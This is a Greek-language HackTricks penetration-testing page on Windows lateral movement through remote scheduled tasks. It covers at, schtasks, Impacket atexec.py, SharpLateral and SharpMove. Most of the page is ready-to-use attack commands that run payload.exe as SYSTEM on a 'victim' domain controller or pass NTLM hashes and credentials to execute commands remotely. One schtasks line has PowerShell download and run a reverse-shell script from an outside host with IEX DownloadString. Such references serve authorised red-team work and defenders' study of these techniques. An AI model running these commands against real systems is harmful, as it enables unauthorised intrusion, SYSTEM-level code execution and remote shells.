# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Πώς λειτουργεί

Με διοικητική πρόσβαση σε έναν κεντρικό υπολογιστή Windows, ένας χειριστής μπορεί να δημιουργήσει και να εκκινήσει απομακρυσμένα μια προγραμματισμένη εργασία. Η επιλογή `/S` επιλέγει τον απομακρυσμένο κεντρικό υπολογιστή, οι επιλογές `/U` και `/P` παρέχουν διαπιστευτήρια για τη δημιουργία της εργασίας όταν χρειάζεται, ενώ η `/RU` επιλέγει τον λογαριασμό με τον οποίο εκτελείται η εργασία. Η εντολή στην οποία παραπέμπει η επιλογή `/TR` πρέπει να υπάρχει στο απομακρυσμένο σύστημα.<sup>[[1]](#references)</sup>

Η παλαιότερη εντολή `at` μπορεί επίσης να προγραμματίσει μια εντολή σε απομακρυσμένο κεντρικό υπολογιστή, όταν εκτελείται η υπηρεσία Schedule. Εκτελεί τις προγραμματισμένες εργασίες με τον λογαριασμό υπηρεσίας, που συνήθως είναι ο `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Δημιουργήστε την εργασία και, στη συνέχεια, εκκινήστε την:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Για παράδειγμα:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Για μια επαναλαμβανόμενη εβδομαδιαία εργασία, χρησιμοποιήστε ένα έγκυρο εβδομαδιαίο πρόγραμμα και ορίστε ρητά την ημέρα:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Μια ενέργεια εργασίας μπορεί επίσης να εκκινήσει απευθείας το PowerShell. Το ακόλουθο παράδειγμα εργαστηρίου κατεβάζει και εκτελεί ένα σενάριο· φιλοξενήστε το ωφέλιμο φορτίο μόνο σε υποδομή που έχει εγκριθεί για την αξιολόγηση:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Το `atexec.py` του Impacket αυτοματοποιεί την απομακρυσμένη εκτέλεση εντολών μέσω της υπηρεσίας Task Scheduler και υποστηρίζει έλεγχο ταυτότητας με κωδικό πρόσβασης, κατακερματισμό NTLM ή Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` μέσω SMB

Εκτέλεση εντολών μέσω του Χρονοδιαγράμματος εργασιών (με χρήση του _\pipe\atsvc_ μέσω SMB).\
Στο **kali** βρίσκεται στο /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral και SharpMove

Το SharpLateral παρέχει μια μέθοδο εκτέλεσης μέσω προγραμματισμένης εργασίας:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

Το SharpMove παρέχει μια ακόμη υλοποίηση του Task Scheduler:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Περισσότερες πληροφορίες σχετικά με τη [**χρήση του schtasks με silver tickets εδώ**](../active-directory-methodology/silver-ticket.md#host).

Αφαιρέστε τις δοκιμαστικές εργασίες μετά τη χρήση:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Microsoft Learn - δημιουργία schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - εντολή `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
